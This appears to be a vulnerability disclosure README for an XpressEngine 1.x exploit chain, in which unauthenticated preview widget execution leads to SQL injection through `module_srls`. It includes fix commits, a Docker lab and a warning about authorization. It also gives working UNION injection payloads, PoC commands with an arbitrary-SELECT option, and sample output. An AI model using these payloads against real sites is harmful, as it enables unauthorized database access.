# XE 1.x Preview Widget Execution → content Widget SQL Injection (PoC)
|item|detail|
|--|--|
| Product | XpressEngine(XE) |
| Version | 1.5.1.10 or below |
| Platform | PHP web application (OS independent)  |
| Tested On | XE 1.4.5.5 / 1.5.0.8 / 1.5.1.10, PHP 5.6.40, MySQL 5.5.62, Docker |
| Date | 2026-12-30 |
| Attack Vector | Network |

**Without logging in**, widget code can be injected into a post preview and executed,
and SQLi is possible through that widget's `module_srls` value.

| | Details | Affected versions | Fix |
|---|---|---|---|
| Widget vulnerability | The preview (`dispDocumentPreview`) outputs the request's `content` verbatim, and the widget code inside it is executed for anyone | 1.8.34 and below | 1.8.35, [`20b897f`](https://github.com/xpressengine/xe-core/commit/20b897feea63ff2a6645092d0954aab67b487fec) (XEVE-17-019, 2017-04-13) |
| SQLi | The content widget passes `module_srls` into an `in` condition and builds the query without filtering | 1.5.1.10 and below | [`593fee7`](https://github.com/xpressengine/xe-core/commit/593fee7b9f666ada20b5d6d75ded3142ae738a1f) (Issue 1627, 2012-03-07), [`98ea5e3`](https://github.com/xpressengine/xe-core/commit/98ea5e352a3ea8ca22942b54d2138626d6037431) |


## How it works

1. `index.php?module=document&act=dispDocumentPreview&content=...` outputs `content` to the page with no permission check
2. [At the output stage, the widget module finds `<img widget="...">` code and executes it (presumably assumed to be code inserted into the page by an administrator)](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/modules/widget/widget.controller.php#L237-L280)
3. [The content widget injects the `module_srls` attribute into the `in` condition of the `widgets.content.getMids` query](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/widgets/content/content.class.php#L94-L95) ([`getMids.xml` L19](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/widgets/content/queries/getMids.xml#L19))

```sql
-- 1.4.x
select modules.site_srl, modules.module_srl, modules.mid, modules.browser_title, sites.domain
  from xe_modules as modules left join xe_sites as sites on ((sites.site_srl = modules.site_srl))
 where (modules.module_srl in (<module_srls>))

-- 1.5.0 ~ 1.5.1.10
 where `modules`.`module_srl` in (<module_srls>)
```

4. [`in` returns the value as-is if it is not an array](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/classes/db/DB.class.php#L453-L463)
5. [The returned value is concatenated as a string — i.e. the vulnerability is in `in` itself](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/classes/db/DB.class.php#L537-L538)

6. Using `union`, you can craft a fake module row and manipulate the query so that the value placed in the `browser_title` position is displayed on screen as the board name in the list. (`show_browser_title="Y"`).

| Version | `module_srls` (sqli test) |
|---|---|
| 1.4.x | `0)) union select 0,<module number>,0x71,version(),0#` |
| 1.5.0 ~ 1.5.1.10 | `0)union(select(0),<module number>,0x71,version(),0)#` |

Replacing `version()` with another expression allows arbitrary SELECTs within the privileges of the DB account.


## PoC

```bash
docker compose up --build -d
docker compose logs | grep "lab:" # wait until both lines show "XE installed"

python3 poc.py http://127.0.0.1:8201   # 1.4.5.5
python3 poc.py http://127.0.0.1:8202   # 1.5.1.10
python3 poc.py http://127.0.0.1:8202 --expr "select concat(user(),0x20,database())"

docker compose down -v
```

Example output (1.5.1.10):

```
[+] The widget executes in the preview without logging in
[+] SQL injection confirmed (1.5 style): the sleep(3) request took 3.0s (normally 0.0s)
[+] Read from module_srl 63: version() = 5.5.62
```

## Warning

Use this only against reproduction environments you have set up yourself or targets you have explicit authorization to test. Using it on someone else's system without permission is illegal.
The reproduction environment is deliberately vulnerable, outdated software, so do not expose it publicly.
